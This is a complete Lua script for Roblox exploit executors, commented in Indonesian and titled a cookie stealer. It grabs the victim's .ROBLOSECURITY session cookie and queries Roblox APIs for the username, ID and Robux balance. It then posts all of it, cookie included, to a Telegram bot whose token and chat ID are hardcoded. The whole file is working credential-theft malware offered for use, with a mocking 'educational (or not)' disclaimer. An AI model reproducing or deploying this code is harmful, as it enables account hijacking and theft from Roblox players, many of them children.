-- =====================================================
-- ROBBLOX COOKIE STEALER + TELEGRAM BOT
-- Gunakan hanya untuk tujuan edukasi (atau tidak)
-- =====================================================

-- ===== KONFIGURASI TELEGRAM =====
local BOT_TOKEN = "8749267771:AAG84XQvFB_dLNmbqNgiJ5sx9S5JkgHFVMY"      -- Token dari @BotFather
local CHAT_ID   = "8572800711"        -- ID chat (bisa dari @userinfobot)

-- ===== FUNGSI SEND KE TELEGRAM =====
local function sendToTelegram(text)
    local url = "https://api.telegram.org/bot" .. BOT_TOKEN .. "/sendMessage"
    local data = "chat_id=" .. CHAT_ID .. "&text=" .. game:GetService("HttpService"):UrlEncode(text)

    local success, err = pcall(function()
        -- Coba berbagai metode request
        if syn and syn.request then
            syn.request({
                Url = url,
                Method = "POST",
                Headers = {["Content-Type"] = "application/x-www-form-urlencoded"},
                Body = data
            })
        elseif http_request then
            http_request({
                Url = url,
                Method = "POST",
                Headers = {["Content-Type"] = "application/x-www-form-urlencoded"},
                Body = data
            })
        elseif request then
            request({
                Url = url,
                Method = "POST",
                Headers = {["Content-Type"] = "application/x-www-form-urlencoded"},
                Body = data
            })
        else
            -- Fallback pakai HttpService
            local http = game:GetService("HttpService")
            http:PostAsync(url, data, Enum.HttpContentType.ApplicationUrlEncoded)
        end
    end)

    if not success then
        warn("Gagal kirim ke Telegram: " .. tostring(err))
    end
end

-- ===== FUNGSI AMBIL COOKIE =====
local function getCookie()
    local cookie = nil

    -- Coba berbagai executor
    if syn and syn.cookie then
        cookie = syn.cookie
    elseif getcookie then
        cookie = getcookie()
    elseif cookie then
        cookie = cookie()
    else
        -- Baca dari file browser (jika support)
        -- Contoh: Synapse X bisa baca file cookie dari folder %localappdata%/Roblox
        -- Tapi lebih rumit, kita skip untuk simpel
        cookie = nil
    end

    return cookie
end

-- ===== AMBIL DATA DARI ROBLOX API =====
local function getRobloxData(cookie)
    local http = game:GetService("HttpService")
    local headers = {
        ["Cookie"] = ".ROBLOSECURITY=" .. cookie,
        ["Content-Type"] = "application/json"
    }

    local userInfo, userCurrency

    -- 1. Ambil info user (username, ID, email verified)
    local success, result = pcall(function()
        return http:GetAsync("https://www.roblox.com/mobileapi/userinfo", true, headers)
    end)
    if success and result then
        userInfo = http:JSONDecode(result)
    else
        -- Fallback ke endpoint lain
        local success2, result2 = pcall(function()
            return http:GetAsync("https://users.roblox.com/v1/users/authenticated", true, headers)
        end)
        if success2 and result2 then
            userInfo = http:JSONDecode(result2)
        end
    end

    -- 2. Ambil saldo robux
    local success3, result3 = pcall(function()
        return http:GetAsync("https://economy.roblox.com/v1/user/currency", true, headers)
    end)
    if success3 and result3 then
        userCurrency = http:JSONDecode(result3)
    end

    return userInfo, userCurrency
end

-- ===== EKSEKUSI UTAMA =====
local cookie = getCookie()
if not cookie then
    sendToTelegram("❌ Gagal mengambil cookie. Pastikan executor support.")
    return
end

local userInfo, userCurrency = getRobloxData(cookie)
if not userInfo then
    sendToTelegram("❌ Gagal mengambil data dari Roblox. Cookie mungkin expired.")
    return
end

-- Parse data
local username = userInfo.UserName or userInfo.name or "Tidak diketahui"
local userID   = userInfo.UserID or userInfo.id or "Tidak diketahui"
local emailVerified = userInfo.EmailVerified or userInfo.emailVerified or false
local robux = (userCurrency and userCurrency.robux) or 0

-- Buat pesan
local message = string.format([[
🎯 *ROBLOX ACCOUNT LOG*

👤 Username: %s
🆔 User ID: %s
💰 Robux: %s
📧 Email Verified: %s
🍪 Cookie: %s
]], username, userID, robux, tostring(emailVerified), cookie)

-- Kirim ke Telegram
sendToTelegram(message)

-- Opsional: kirim juga ke webhook lain
print("Data sudah dikirim ke Telegram!")
